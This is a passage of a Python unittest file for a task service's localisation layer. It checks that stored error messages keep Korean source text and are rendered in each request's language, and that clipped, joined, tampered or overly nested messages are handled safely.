        finally:
            huggingface_hub.HfApi, huggingface_hub.hf_hub_download, model_sources._get = old[:3]
            os.environ.pop("EFANTAS_EXTRA_MODELS", None) if old[3] is None else os.environ.__setitem__("EFANTAS_EXTRA_MODELS", old[3])

    def test_a_failed_command_gives_its_details_again_in_the_language_of_whoever_asks(self):
        """When a failed command is looked up again by its id or resent with the same id, not only the sentence (message) but also the sentences inside the details come in that request's language. The record itself is source text."""
        from tasks.service import ServiceError
        card = {"hf_id": "u/x", "why_not": i18n.Msg("model.why_not.pt_only"), "export_hint": {"what": i18n.Msg("model.export_hint.what"), "example": "yolo export model=best.pt format=onnx"}}

        def boom():
            raise ServiceError("format_not_supported", i18n.Msg("model.why_not.pt_only"), 409, details={"card": card, "consent_text": KO["StatusSentencesAreResolvedWhereTheyLeave.test_a_failed_command_gives_its_details_again_in_the_language_of_whoever_asks.boom.1"]})
        body = {"command_id": "cmd_i18n_details_2"}
        with self.assertRaises(ServiceError) as first:
            self.under("en", lambda: self.svc._command("model.install", body, boom))
        sent = self.under("en", first.exception.body)
        self.assertFalse(HANGUL.search(sent["message"] + sent["details"]["card"]["why_not"] + sent["details"]["card"]["export_hint"]["what"]))
        rec = self.svc.store.get_command("cmd_i18n_details_2")
        self.assertEqual(rec["error"]["details"]["card"]["why_not"], KO["StatusSentencesAreResolvedWhereTheyLeave.test_a_failed_command_gives_its_details_again_in_the_language_of_whoever_asks.1"])
        self.assertEqual((rec["error_details"]["card"]["why_not"], "consent_text" in rec["error"]["details"], "consent_text" in rec["error_details"]),
                         ({"$msg": {"id": "model.why_not.pt_only"}}, False, False))          # the consent phrase is kept in neither the source copy nor the packed copy
        for lang, korean in (("en", False), ("ko", True), ("ja", False)):
            with self.assertRaises(ServiceError) as again:
                self.under(lang, lambda: self.svc._command("model.install", body, boom))
            sent = self.under(lang, again.exception.body)
            seen = self.under(lang, lambda: self.svc.get_command("cmd_i18n_details_2"))["command"]["error"]
            for err in (sent, seen):
                texts = [err["message"], err["details"]["card"]["why_not"], err["details"]["card"]["export_hint"]["what"]]
                self.assertEqual([bool(HANGUL.search(x)) for x in texts], [korean] * 3, (lang, texts))
                self.assertEqual(err["details"]["card"]["export_hint"]["example"], "yolo export model=best.pt format=onnx")
                self.assertNotIn("consent_text", err["details"])
        rec["error_details"]["card"]["why_not"] = {"$msg": {"id": "x.renamed_later"}}        # a record whose id has since disappeared — the source details kept with it are used as is
        self.svc.store.put_command("cmd_i18n_details_2", rec)
        seen = self.under("en", lambda: self.svc.get_command("cmd_i18n_details_2"))["command"]["error"]
        self.assertEqual(seen["details"], rec["error"]["details"])
        self.assertFalse(HANGUL.search(seen["message"]))
        self.assertIsNone(i18n.pack({"a": 1, "b": ["x", None]}))                             # no messages, nothing to put on the side
        self.assertIsNone(i18n.unpack(None))
        data = {"m": i18n.Msg("confirm.no_candidates"), "echo": {"$msg": {"id": "confirm.policy"}}, "box": {"$dict": {"a": 1}}, "s": {"$dict": "x"}}
        packed = i18n.pack(data)                                                             # data shaped like the packed form is wrapped in {"$dict": …} — restored as is
        self.assertEqual((packed["echo"], packed["box"], packed["s"]), ({"$dict": {"$msg": {"id": "confirm.policy"}}}, {"$dict": {"$dict": {"a": 1}}}, {"$dict": {"$dict": "x"}}))
        back = i18n.unpack(json.loads(json.dumps(packed)))
        self.assertEqual((back["m"].id, back["echo"], back["box"], back["s"]), ("confirm.no_candidates", {"$msg": {"id": "confirm.policy"}}, {"$dict": {"a": 1}}, {"$dict": "x"}))
        for broken in ("abc", ["x"], 3):                                                     # a tampered or broken side field — no crash, answers with the source details
            rec["error_details"] = broken
            self.svc.store.put_command("cmd_i18n_details_2", rec)
            self.assertEqual(self.under("en", lambda: self.svc.get_command("cmd_i18n_details_2"))["command"]["error"]["details"], rec["error"]["details"])
            with self.assertRaises(ServiceError) as again:
                self.under("en", lambda: self.svc._command("model.install", body, boom))
            self.assertEqual(again.exception.details["card"], rec["error"]["details"]["card"])

    def test_resolving_and_joining_do_not_depend_on_shapes_a_translator_may_leave_out(self):
        import collections
        import shutil
        point = collections.namedtuple("point", "label n")
        self.assertEqual(i18n.resolve({"p": point(i18n.Msg("confirm.estimate.external_default"), 2)}, "en"), {"p": ("Default estimate", 2)})   # a named tuple is kept as is too, without crashing
        a, b = i18n.Msg("confirm.no_candidates"), i18n.Msg("confirm.negated_note")
        keep = i18n.CATALOG_DIR
        tmp = Path(tempfile.mkdtemp(prefix="i18n_join_"))
        try:
            for f in keep.glob("*.json"):
                shutil.copy(f, tmp / f.name)
            ja = json.loads((tmp / "ja.json").read_text(encoding="utf-8"))
            ja["messages"]["confirm.no_candidates"] = "候補がありません。"
            (tmp / "ja.json").write_text(json.dumps(ja, ensure_ascii=False), encoding="utf-8")
            i18n.CATALOG_DIR = tmp
            i18n.catalog.cache_clear()
            self.assertEqual(i18n.sentences(a, b).text("ja"), i18n.sentences(a, b).text("en"))          # if only one sentence is translated, the whole block is in English
            ja["messages"]["confirm.negated_note"] = "否定条件があります。"
            (tmp / "ja.json").write_text(json.dumps(ja, ensure_ascii=False), encoding="utf-8")
            i18n.catalog.cache_clear()
            self.assertNotIn("text.join", i18n.catalog("ja")["messages"])
            self.assertEqual(i18n.sentences(a, b).text("ja"), "候補がありません。 否定条件があります。")   # if all sentences are translated, that language is used even when the joining template is not in the file (default template)
            ja["messages"]["text.join"] = "{first}{rest}"
            (tmp / "ja.json").write_text(json.dumps(ja, ensure_ascii=False), encoding="utf-8")
            i18n.catalog.cache_clear()
            self.assertEqual(i18n.sentences(a, b, a).text("ja"), "候補がありません。否定条件があります。候補がありません。")   # to join without spaces, write the template in that language's file
            for lg in ("ko", "en"):                                                          # even if the joining template is missing from the source · English files, the joined message is a known message (it renders after being stored and read back)
                d = json.loads((tmp / f"{lg}.json").read_text(encoding="utf-8"))
                d["messages"].pop("text.join")
                (tmp / f"{lg}.json").write_text(json.dumps(d, ensure_ascii=False), encoding="utf-8")
            i18n.catalog.cache_clear()
            self.assertTrue(i18n.sentences(a, b).known())
            self.assertEqual(i18n.stored(json.loads(json.dumps(i18n.sentences(a, b).as_dict()))).text("ko"), " ".join(m.text("ko") for m in (a, b)))
        finally:
            i18n.CATALOG_DIR = keep
            i18n.catalog.cache_clear()
            shutil.rmtree(tmp, ignore_errors=True)
        self.assertNotIn("text", self.svc.languages()["migrated"])                           # the joining template is not announced as an API area
        self.assertIn("confirm", self.svc.languages()["migrated"])


class StoredRecords(unittest.TestCase):
    """Stored records: source text in place, ids and values in a side field — rendered in the request language on read. Old records · spots changed since · vanished ids keep the kept text as is."""

    def test_keep_writes_the_source_and_show_resolves_in_the_request_language(self):
        rec = {"state": "failed", "error": {"code": "x", "message": ""}, "rows": [{"why": ""}]}
        m = i18n.Msg("session.not_found", session_id="s7")
        self.assertEqual(i18n.keep(rec, "error.message", m), KO["StoredRecords.test_keep_writes_the_source_and_show_resolves_in_the_request_language.1"])
        i18n.keep(rec, "rows.0.why", i18n.Msg("session.not_found", session_id="s8"), cut=5)
        self.assertEqual((rec["error"]["message"], rec["rows"][0]["why"]), (KO["StoredRecords.test_keep_writes_the_source_and_show_resolves_in_the_request_language.2"], KO["StoredRecords.test_keep_writes_the_source_and_show_resolves_in_the_request_language.3"]))
        json.dumps(rec)                                                                       # records are always JSON
        ko, en = i18n.show(rec, lang="ko"), i18n.show(rec, lang="en")
        self.assertTrue(i18n.SIDE not in ko and i18n.SIDE not in en)                         # the side field never goes out
        self.assertEqual(ko["error"]["message"], KO["StoredRecords.test_keep_writes_the_source_and_show_resolves_in_the_request_language.4"])
        self.assertFalse(HANGUL.search(en["error"]["message"]), en)
        self.assertEqual((len(en["rows"][0]["why"]), en["rows"][0]["why"][-1]), (5, "…"))    # the length limit applied when keeping comes along — other languages get '…' when cut
        long = i18n.Msg("session.not_found", session_id="s" * 50)
        self.assertEqual(i18n.clip(long, 12).text("ko"), long.text("ko")[:12])                # the source text is cut on the spot, as in the original code
        self.assertEqual((len(i18n.clip(long, 12).text("en")), i18n.clip(long, 12).text("en")[-1]), (12, "…"))
        self.assertEqual(i18n.clip(long, 400).text("en"), long.text("en"))                    # unchanged when short
        self.assertEqual(i18n.clip(KO["StoredRecords.test_keep_writes_the_source_and_show_resolves_in_the_request_language.5"], 2), KO["StoredRecords.test_keep_writes_the_source_and_show_resolves_in_the_request_language.6"])                                       # text is cut right away
        self.assertEqual(rec[i18n.SIDE]["error.message"]["msg"]["id"], "session.not_found")  # the original is unchanged
        changed = json.loads(json.dumps(rec))
        changed["error"]["message"] = KO["StoredRecords.test_keep_writes_the_source_and_show_resolves_in_the_request_language.7"]
        self.assertEqual(i18n.show(changed, lang="en")["error"]["message"], KO["StoredRecords.test_keep_writes_the_source_and_show_resolves_in_the_request_language.8"])          # a spot changed since is not overwritten with the old id
        gone = json.loads(json.dumps(rec))
        gone[i18n.SIDE]["error.message"]["msg"]["id"] = "x.renamed_later"
        self.assertEqual(i18n.show(gone, lang="en")["error"]["message"], KO["StoredRecords.test_keep_writes_the_source_and_show_resolves_in_the_request_language.9"])  # if the id vanished: the kept source text
        old = {"error": {"message": KO["StoredRecords.test_keep_writes_the_source_and_show_resolves_in_the_request_language.10"]}}
        self.assertEqual(i18n.show(old, lang="en"), old)                                    # an old record without ids stays as is
        i18n.keep(rec, "error.message", KO["StoredRecords.test_keep_writes_the_source_and_show_resolves_in_the_request_language.11"])
        self.assertNotIn("error.message", rec.get(i18n.SIDE, {}))                            # writing plain text again removes the id kept before
        side, run = {}, {"error": {"message": ""}}
        i18n.keep(run, "error.message", m, side=side)
        self.assertNotIn(i18n.SIDE, run)                                                     # contract document: the side field lives outside the record (in a side file)
        self.assertFalse(HANGUL.search(i18n.show(run, side, lang="en")["error"]["message"]))
        with self.assertRaises(KeyError):
            i18n.keep(run, "nope.message", m)                                                # does not write to a spot that does not exist (so nothing is silently lost)
        for bad in (None, [], "x"):                                                          # also writes to a tampered record whose side field is not a dict (puts a new one)
            odd = {"error": {"message": ""}, i18n.SIDE: bad}
            i18n.keep(odd, "error.message", m)
            self.assertEqual(odd[i18n.SIDE]["error.message"]["msg"]["id"], "session.not_found")
        self.assertEqual((i18n.clip("abc", 0), i18n.clip("abc", -3), i18n.clip(m, 0).text("ko")), ("abc", "abc", m.text("ko")))   # 0 or less does not cut
        cut = {"w": ""}
        i18n.keep(cut, "w", i18n.Msg("session.not_found", session_id="s" * 40), cut=7)
        self.assertEqual((i18n.kept(cut, "w").text("ko"), len(i18n.kept(cut, "w").text("en"))), (cut["w"], 7))   # inserting also applies the length limit from keeping


    def test_overgrown_stored_sentences_fall_back_to_the_stored_text(self):
        """If a hand-edited record nests messages without end (a template using the same value twice · a default written into the record · very deep joining), it is not rendered and the kept text is used as is — finishing at once.
        A few levels of nesting · joins longer than real records are rendered as usual."""
        import time

        def nest(mid, key, depth, leaf, default=None, **more):
            d = {"id": mid, "params": {key: leaf, **more}, **({"default": default} if default else {})}
            for _ in range(depth):
                d = {"id": mid, "params": {key: {"$msg": d}, **more}, **({"default": default} if default else {})}
            return d
        plate = dict(conds="c", yes="1", no="0", unknown="0", skipped="", note="")
        deep = KO["StoredRecords.test_overgrown_stored_sentences_fall_back_to_the_stored_text.1"]
        for i in range(400):
            deep = {"$msg": {"id": "text.list", "params": {"first": f"p{i}", "sep": ", ", "rest": deep}}}
        mid = KO["StoredRecords.test_overgrown_stored_sentences_fall_back_to_the_stored_text.2"]
        for i in range(300):                                                                    # work · text are within the limits — caught by depth alone (rendering would overflow the recursion)
            mid = {"$msg": {"id": "text.list", "params": {"first": f"p{i}", "sep": ", ", "rest": mid}}}
        grown = [nest("run.summary.reading.parent_note.plate", "parent", 30, KO["StoredRecords.test_overgrown_stored_sentences_fall_back_to_the_stored_text.3"], **plate),     # a template using the same value twice — 2^30 renders
                 nest("x.not_in_any_catalog", "a", 14, KO["StoredRecords.test_overgrown_stored_sentences_fall_back_to_the_stored_text.4"], default="{a}{a}{a}{a}"),          # a default written into the record — 4^14 times
                 deep["$msg"], mid["$msg"],                                                     # joining deep enough to overflow the recursion
                 {"id": "x.not_in_any_catalog", "default": "{s}" * 20000, "params": {"s": "x" * 100000}},   # the template uses a text value many times — 2 billion characters if rendered
                 nest("x.not_in_any_catalog", "a", 5, "x" * 10000, default="{a}{a}{a}{a}"),
                 nest("run.summary.reading.parent_note.plate", "parent", 9, "x" * 100000, **plate)]
        t0 = time.time()
        for d in grown:
            self.assertIsNone(i18n.stored(d))
            self.assertEqual(i18n.render(d, "en", default=KO["StoredRecords.test_overgrown_stored_sentences_fall_back_to_the_stored_text.5"]), KO["StoredRecords.test_overgrown_stored_sentences_fall_back_to_the_stored_text.6"])
            rec = {"why": KO["StoredRecords.test_overgrown_stored_sentences_fall_back_to_the_stored_text.7"], i18n.SIDE: {"why": {"msg": d, "src": i18n.text_digest(KO["StoredRecords.test_overgrown_stored_sentences_fall_back_to_the_stored_text.8"])}}}
            self.assertEqual((i18n.show(rec, lang="en")["why"], i18n.kept(rec, "why")), (KO["StoredRecords.test_overgrown_stored_sentences_fall_back_to_the_stored_text.9"], KO["StoredRecords.test_overgrown_stored_sentences_fall_back_to_the_stored_text.10"]))
            self.assertIsNone(i18n.unpack({"x": {"$msg": d}}))
        self.assertLess(time.time() - t0, 2.0)
        sunk = KO["StoredRecords.test_overgrown_stored_sentences_fall_back_to_the_stored_text.11"]                                                                             # a depth where restoring (from_dict) alone overflows the recursion — reachable only via an in-memory record
        for i in range(1500):
            sunk = {"$msg": {"id": "text.list", "params": {"first": "p", "sep": ",", "rest": sunk}}}
        self.assertIsNone(i18n.stored(sunk["$msg"]))
        keep = i18n.CATALOG_DIR                                                                  # counts taken from templates are cleared when the language file is reloaded, and counts from a half-read file are not kept
        tmp = Path(tempfile.mkdtemp(prefix="i18n_uses_"))
        try:
            i18n.CATALOG_DIR = tmp
            i18n.catalog.cache_clear()
            for lg in ("ko", "en"):
                (tmp / f"{lg}.json").write_text('{"_meta": {}, "messages": {"t.x": "{a', encoding="utf-8")   # a half-written file
            self.assertEqual(i18n._frame_uses("t.x"), ((), 0))
            for lg in ("ko", "en"):                                                              # after it is fully written — recounted without clearing (the half-read count was not kept)
                (tmp / f"{lg}.json").write_text(json.dumps({"_meta": {}, "messages": {"t.x": "{a}{a}"}}), encoding="utf-8")
            self.assertEqual(i18n._frame_uses("t.x"), ((("a", 2),), 6))
            for frame in ("{a}", "{a}{a}"):
                for lg in ("ko", "en"):
                    (tmp / f"{lg}.json").write_text(json.dumps({"_meta": {}, "messages": {"t.x": frame}}), encoding="utf-8")
                i18n.catalog.cache_clear()
                self.assertEqual(i18n.stored({"id": "t.x", "params": {"a": "x" * 150000}}) is None, frame == "{a}{a}", frame)   # used twice it is 300,000 characters — over the limit
        finally:
            i18n.CATALOG_DIR = keep
            i18n.catalog.cache_clear()
            __import__("shutil").rmtree(tmp, ignore_errors=True)
        t1 = time.time()                                                                        # a default with many placeholders is also measured at once (the count is not quadratic in the number of placeholders)
        i18n.stored({"id": "x.not_in_any_catalog", "default": "".join(f"{{p{i}}}" for i in range(20000)), "params": {"p0": {"$msg": {"id": "run.summary.reason.occluded"}}}})
        self.assertLess(time.time() - t1, 1.0)
        self.assertIsNotNone(i18n.stored(nest("run.summary.reading.parent_note.plate", "parent", 3, KO["StoredRecords.test_overgrown_stored_sentences_fall_back_to_the_stored_text.12"], **plate)))
        chain = KO["StoredRecords.test_overgrown_stored_sentences_fall_back_to_the_stored_text.13"]
        for i in range(40):                                                                    # the deepest record on this PC had depth 15
            chain = {"$msg": {"id": "text.list", "params": {"first": {"$msg": {"id": "run.summary.reason.occluded"}}, "sep": ", ", "rest": chain}}}
        self.assertEqual(i18n.stored(chain["$msg"]).text("en"), ", ".join(["occluded"] * 40) + KO["StoredRecords.test_overgrown_stored_sentences_fall_back_to_the_stored_text.14"])

class RunFailuresAreReadInTheRequestLanguage(unittest.TestCase):
    """Server sentences for run failures · restart recovery (6b): the run record (run.json — a contract document, so no fields are added) gets the source text (Korean) as is, and the ids and values
    go into a side file in the run folder (messages.json). When sent out as a response (shown_run), they are rendered in that request's language. The worker process carries the id and values on its error line."""

    @classmethod
    def setUpClass(cls):
        from tasks.service import TaskService
        cls.root = Path(tempfile.mkdtemp(prefix="i18n_runfail_"))
        cls.svc = TaskService(root=cls.root, server_instance_id="srv_i18n_runfail")

    @classmethod
    def tearDownClass(cls):
        import shutil
        shutil.rmtree(cls.root, ignore_errors=True)

    under = staticmethod(StatusSentencesAreResolvedWhereTheyLeave.under)

    def record(self, rid, state="preparing"):
        from tasks import contract, device
        now = device.now()
        run = {"spec_version": contract.SPEC_VERSION["run"], "run_id": rid, "task_id": "task_i18n", "plan_id": "plan_i18n", "plan_revision": 1, "plan_sha256": "0" * 64,
               "command_id": "cmd_" + rid, "server_instance_id": "srv_i18n_runfail", "device_id": "pc", "input_ids": ["in_i18n"], "state": state,
               "readiness": {"state": "ready", "reasons": []}, "quality": {"confirmed": False, "basis": "none", "scope": KO["RunFailuresAreReadInTheRequestLanguage.record.1"]}, "created_at": now, "updated_at": now,
               "node_states": [{"node_id": "src", "state": "running"}, {"node_id": "det", "state": "pending"}]}
        contract.validate("run", run)
        self.svc.store.put_run(run)
        return self.svc.store.get_run(rid)

    def shown(self, lang, rid):
        return self.under(lang, lambda: self.svc.shown_run(self.svc.get_run(rid)))

    def test_a_failed_run_keeps_korean_in_the_record_and_answers_in_the_request_language(self):
        rid = "run_i18n_fail_1"
        run = self.record(rid)
        self.under("en", lambda: self.svc._fail(run, "input_missing", i18n.Msg("run.fail.input_file_missing"), node_id="src"))   # even a failure during an English request records the source text
        stored = self.svc.store.get_run(rid)
        ko = KO["RunFailuresAreReadInTheRequestLanguage.test_a_failed_run_keeps_korean_in_the_record_and_answers_in_the_request_language.1"]
        self.assertEqual((stored["state"], stored["error"]["message"], stored["node_states"][0]["error"]["message"]), ("failed", ko, ko))
        self.assertNotIn(i18n.SIDE, stored)                                                   # no field is added to the contract document
        side = json.loads((self.svc.store.run_dir(rid) / "messages.json").read_text(encoding="utf-8"))
        self.assertEqual(sorted(side), ["error.message", "node_states.0.error.message"])
        self.assertEqual(self.shown("ko", rid), stored)                                        # a source-language request gets the written text as is
        en = self.shown("en", rid)
        self.assertEqual((en["error"]["message"], en["node_states"][0]["error"]["message"]), ("The registered input file is missing.",) * 2)
        rest = ("error", "node_states")
        self.assertEqual({k: v for k, v in en.items() if k not in rest}, {k: v for k, v in stored.items() if k not in rest})   # other fields · codes unchanged
        self.assertEqual((en["error"]["code"], en["node_states"][1]), (stored["error"]["code"], stored["node_states"][1]))
        self.assertEqual(self.shown("ja", rid)["error"]["message"], en["error"]["message"])  # in English if missing in that language
        json.dumps(en)
        self.assertEqual(self.svc.store.get_run(rid), stored)                                  # making a response copy leaves the record unchanged

    def test_the_worker_sends_the_sentence_id_with_its_korean_text(self):
        """The real worker process: a plan without an input file → source text plus id · values on the error line. The server takes that line, writes the sent text into the record, and answers in the request language."""
        import subprocess
        work = Path(tempfile.mkdtemp(prefix="i18n_worker_", dir=self.root))
        job = {"run_id": "run_i18n_w", "evidence_dir": str(work / "evidence"), "input": {"input_id": "in_i18n", "path": str(work / "gone.png"), "sha256": "0" * 64},
               "plan": {"nodes": [{"node_id": "src", "block": "source.image", "params": {"input_id": "in_i18n"}}], "edges": [],
                        "inputs": [{"input_id": "in_i18n", "sha256": "0" * 64}]}}
        (work / "job.json").write_text(json.dumps(job), encoding="utf-8")
        out = subprocess.run([sys.executable, "-B", str(Path(i18n.__file__).with_name("worker.py")), str(work / "job.json")], capture_output=True, text=True,
                             timeout=300, stdin=subprocess.DEVNULL)
        lines = [json.loads(x) for x in out.stdout.splitlines() if x.startswith("{")]
        err = next((x for x in lines if x.get("type") == "error"), None)
        self.assertIsNotNone(err, out.stderr[-800:])
        self.assertEqual((err["code"], err["message"], err["msg"], err["node_id"]),
                         ("input_missing", KO["RunFailuresAreReadInTheRequestLanguage.test_the_worker_sends_the_sentence_id_with_its_korean_text.1"], {"id": "run.fail.input_file_gone"}, "src"))
        rid = "run_i18n_fail_w"
        self.svc._worker_failed(self.record(rid), err)
        self.assertEqual(self.svc.store.get_run(rid)["error"]["message"], err["message"])
        self.assertEqual(self.shown("en", rid)["error"]["message"], "The registered input file is missing (deleted or moved).")

    def test_a_long_worker_error_is_cut_to_the_same_length_in_every_language(self):
        long = i18n.clip(i18n.Msg("run.fail.detector_load_failed", error="RuntimeError: " + KO["RunFailuresAreReadInTheRequestLanguage.test_a_long_worker_error_is_cut_to_the_same_length_in_every_language.1"] * 400), 600)
        line = {"type": "error", "code": "model_load_failed", "message": i18n.source_text(long), "retryable": True, "node_id": "det",
                "msg": json.loads(json.dumps(long.as_dict()))}                                # the worker process's report line is JSON
        self.assertEqual(line["message"], (KO["RunFailuresAreReadInTheRequestLanguage.test_a_long_worker_error_is_cut_to_the_same_length_in_every_language.2"] + KO["RunFailuresAreReadInTheRequestLanguage.test_a_long_worker_error_is_cut_to_the_same_length_in_every_language.3"] * 400)[:600])   # the same text as the original [:600]
        rid = "run_i18n_fail_long"
        self.svc._worker_failed(self.record(rid), line)
        stored = self.svc.store.get_run(rid)
        self.assertEqual((stored["error"]["message"], stored["error"]["retryable"], stored["node_states"][1]["error"]["message"]), (line["message"], True, line["message"]))
        en = self.shown("en", rid)["error"]["message"]
        self.assertTrue(en.startswith(KO["RunFailuresAreReadInTheRequestLanguage.test_a_long_worker_error_is_cut_to_the_same_length_in_every_language.4"]), en[:80])   # the Python error text (a value) is inserted as is
        self.assertEqual((len(en), en[-1]), (600, "…"))

    def test_lines_from_an_older_worker_and_ids_that_disappeared_keep_the_text_sent(self):
        for n, extra in enumerate(({}, {"msg": {"id": "run.fail.renamed_later"}}, {"msg": KO["RunFailuresAreReadInTheRequestLanguage.test_lines_from_an_older_worker_and_ids_that_disappeared_keep_the_text_sent.1"]})):
            rid = f"run_i18n_fail_old_{n}"
            self.svc._worker_failed(self.record(rid), {"type": "error", "code": "input_missing", "message": KO["RunFailuresAreReadInTheRequestLanguage.test_lines_from_an_older_worker_and_ids_that_disappeared_keep_the_text_sent.2"], "retryable": False,
                                                       "node_id": "src", **extra})
            self.assertEqual(self.shown("en", rid)["error"]["message"], KO["RunFailuresAreReadInTheRequestLanguage.test_lines_from_an_older_worker_and_ids_that_disappeared_keep_the_text_sent.3"], extra)
            self.assertFalse((self.svc.store.run_dir(rid) / "messages.json").exists(), extra)
        rid = "run_i18n_fail_other_build"                                                    # if the server knows the id, it records the source text it rendered itself (even if it differs from the text the worker sent)
        self.svc._worker_failed(self.record(rid), {"type": "error", "code": "input_missing", "message": KO["RunFailuresAreReadInTheRequestLanguage.test_lines_from_an_older_worker_and_ids_that_disappeared_keep_the_text_sent.4"], "retryable": False,
                                                   "node_id": "src", "msg": {"id": "run.fail.input_file_gone"}})
        self.assertEqual(self.svc.store.get_run(rid)["error"]["message"], KO["RunFailuresAreReadInTheRequestLanguage.test_lines_from_an_older_worker_and_ids_that_disappeared_keep_the_text_sent.5"])
        self.assertEqual(self.shown("en", rid)["error"]["message"], "The registered input file is missing (deleted or moved).")
        rid = "run_i18n_fail_edited"
        self.svc._fail(self.record(rid), "input_missing", i18n.Msg("run.fail.input_file_missing"), node_id="src")
        edited = self.svc.store.get_run(rid)
        edited["error"]["message"] = KO["RunFailuresAreReadInTheRequestLanguage.test_lines_from_an_older_worker_and_ids_that_disappeared_keep_the_text_sent.6"]
        self.svc.store.put_run(edited)
        en = self.shown("en", rid)
        self.assertEqual((en["error"]["message"], en["node_states"][0]["error"]["message"]), (KO["RunFailuresAreReadInTheRequestLanguage.test_lines_from_an_older_worker_and_ids_that_disappeared_keep_the_text_sent.7"], "The registered input file is missing."))   # only the spot changed since keeps its written text
        (self.svc.store.run_dir(rid) / "messages.json").write_text("[1, 2]", encoding="utf-8")
        self.assertEqual(self.shown("en", rid), self.svc.store.get_run(rid))                  # a corrupt side file — the written text as is

    def test_a_run_cut_short_by_a_restart_says_so_in_the_request_language(self):
        from tasks.service import TaskService
        rid = "run_i18n_restart"
        self.record(rid, state="running")
        TaskService(root=self.root, server_instance_id="srv_i18n_runfail_2").recover()      # a restarted server (same store)
        stored = self.svc.store.get_run(rid)
        self.assertEqual((stored["state"], stored["error"], stored["recovery"]),
                         ("interrupted", {"code": "server_restarted", "retryable": True, "message": KO["RunFailuresAreReadInTheRequestLanguage.test_a_run_cut_short_by_a_restart_says_so_in_the_request_language.1"]},
                          {"state": "none", "attempt": 0, "limit": 0, "reason": KO["RunFailuresAreReadInTheRequestLanguage.test_a_run_cut_short_by_a_restart_says_so_in_the_request_language.2"]}))
        self.assertEqual((list(stored["error"]), list(stored["recovery"])), (["code", "retryable", "message"], ["state", "attempt", "limit", "reason"]))   # the field order is as before too
        en = self.shown("en", rid)
        self.assertEqual((en["error"]["message"], en["recovery"]["reason"]),
                         ("The run could not finish because the server restarted. Start a new run with the same plan.", "v0 does not retry automatically"))

    def test_a_changed_configuration_is_listed_in_one_language(self):
        items = [i18n.Msg("run.drift.calibration"), i18n.Msg("run.drift.domain_version", domain="urban_street", old="3", new="4")]
        m = i18n.Msg("run.fail.config_drift", items=i18n.joined(items, "; "))
        self.assertEqual(m.text("ko"), KO["RunFailuresAreReadInTheRequestLanguage.test_a_changed_configuration_is_listed_in_one_language.1"])
        self.assertEqual(m.text("en"), "The run configuration changed after the plan was made. Make a new plan and check again: "
                                       "Attribute measurement baseline changed; Domain urban_street version 3 → 4")
        self.assertEqual(i18n.stored(json.loads(json.dumps(m.as_dict()))).text("en"), m.text("en"))   # the same after storing in the side file and reading back
        self.assertEqual((i18n.joined([], "; "), i18n.joined([None, items[0], None], "; ")), ("", items[0]))
        self.assertEqual(i18n.joined(["a", items[0], "c"], " · ").text("en"), "a · Attribute measurement baseline changed · c")
        rid = "run_i18n_drift"
        self.svc._fail(self.record(rid), "config_changed", m, node_id="det")
        self.assertEqual((self.svc.store.get_run(rid)["error"]["message"], self.shown("en", rid)["error"]["message"]), (m.text("ko"), m.text("en")))

    def test_a_worker_that_could_not_read_its_sentence_file_does_not_leave_the_id_or_english_in_the_record(self):
        """The worker process re-reads the message files on every error — in the middle of an update it sends the id (could read neither) or English (could not read only the Korean file) instead of the source text.
        If the server knows the id, it records the source text it rendered itself (so an id · English never stays in the run record for good)."""
        for n, sent in enumerate(("run.fail.input_file_gone", "The registered input file is missing (deleted or moved).")):
            rid = f"run_i18n_fail_raw_{n}"
            self.svc._worker_failed(self.record(rid), {"type": "error", "code": "input_missing", "message": sent, "retryable": False,
                                                       "node_id": "src", "msg": {"id": "run.fail.input_file_gone"}})
            self.assertEqual(self.svc.store.get_run(rid)["error"]["message"], KO["RunFailuresAreReadInTheRequestLanguage.test_a_worker_that_could_not_read_its_sentence_file_does_not_leave_the_id_or_english_in_the_record.1"], sent)
            self.assertEqual(self.shown("en", rid)["error"]["message"], "The registered input file is missing (deleted or moved).", sent)
        long = i18n.clip(i18n.Msg("run.fail.detector_load_failed", error="RuntimeError: boom"), 600)   # a clipped message exposes its inner id as is
        rid = "run_i18n_fail_raw_clip"
        self.svc._worker_failed(self.record(rid), {"type": "error", "code": "model_load_failed", "message": "run.fail.detector_load_failed", "retryable": True,
                                                   "node_id": "det", "msg": json.loads(json.dumps(long.as_dict()))})
        self.assertEqual(self.svc.store.get_run(rid)["error"]["message"], KO["RunFailuresAreReadInTheRequestLanguage.test_a_worker_that_could_not_read_its_sentence_file_does_not_leave_the_id_or_english_in_the_record.2"])

    def test_cut_sentences_carry_bounded_values_and_read_the_same(self):
        """Clipped messages (clip) · spots written with a cut (keep's cut): stored data · report lines carry text values only up to the cut length + 1 characters —
        the outgoing text is the same as before shortening, in every language (templates with text before the value · templates starting with the value · shorter/longer cuts inside, length boundaries)."""
        n = 40

        def whole(m, lang):
            return i18n._cut(m.text(lang), n, lang)

        def texts(d):
            if isinstance(d, dict):
                return [x for k, v in d.items() if k != "id" for x in texts(v)]
            return [d] if isinstance(d, str) else []
        for size in (n - 2, n - 1, n, n + 1, n + 2, 3 * n):
            v = (KO["RunFailuresAreReadInTheRequestLanguage.test_cut_sentences_carry_bounded_values_and_read_the_same.1"] * size)[:size]
            for m in (i18n.Msg("run.fail.detector_load_failed", error=v), i18n.Msg("text.join", first=v, rest=KO["RunFailuresAreReadInTheRequestLanguage.test_cut_sentences_carry_bounded_values_and_read_the_same.2"]),
                      i18n.Msg("text.list", first=v, sep="", rest=""),                      # a template that is just one value — if the shortened length were n, the '…' would differ here (it must be n+1)
                      i18n.Msg("text.join", first=i18n.clip(i18n.Msg("run.fail.result_invalid", error=v), n // 2), rest=v),
                      i18n.Msg("text.join", first=i18n.clip(i18n.Msg("run.fail.result_invalid", error=v), 2 * n), rest="x")):
                c = i18n.clip(m, n)
                rec = {"w": ""}
                i18n.keep(rec, "w", m, cut=n)
                for lang in ("ko", "en", "ja"):
                    self.assertEqual(c.text(lang), whole(m, lang), (size, m.id, lang))
                    self.assertEqual(i18n.show(rec, lang=lang)["w"], whole(m, lang) if lang != "ko" else rec["w"], (size, m.id, lang))
                self.assertEqual(rec["w"], whole(m, "ko"))
                limit = 2 * n + 1 if m.params.get("rest") == "x" else n + 1                  # a value under a longer inner cut (2n) is kept up to that length + 1 (so the result is the same)
                self.assertLessEqual(max(len(x) for x in texts(c.as_dict()) + texts(rec[i18n.SIDE]["w"]["msg"])), limit, (size, m.id))
        for n2, cut, v in ((10, 5, "a" + " " * 20), (300, 100, "ab" + " " * 300 + "cd"), (400, 200, "ab" + " " * 500 + "cd"), (600, 200, " " * 900)):
            # a longer cut sits inside a shorter cut and text follows it — the inner '…' and trailing-space trimming must happen as before shortening
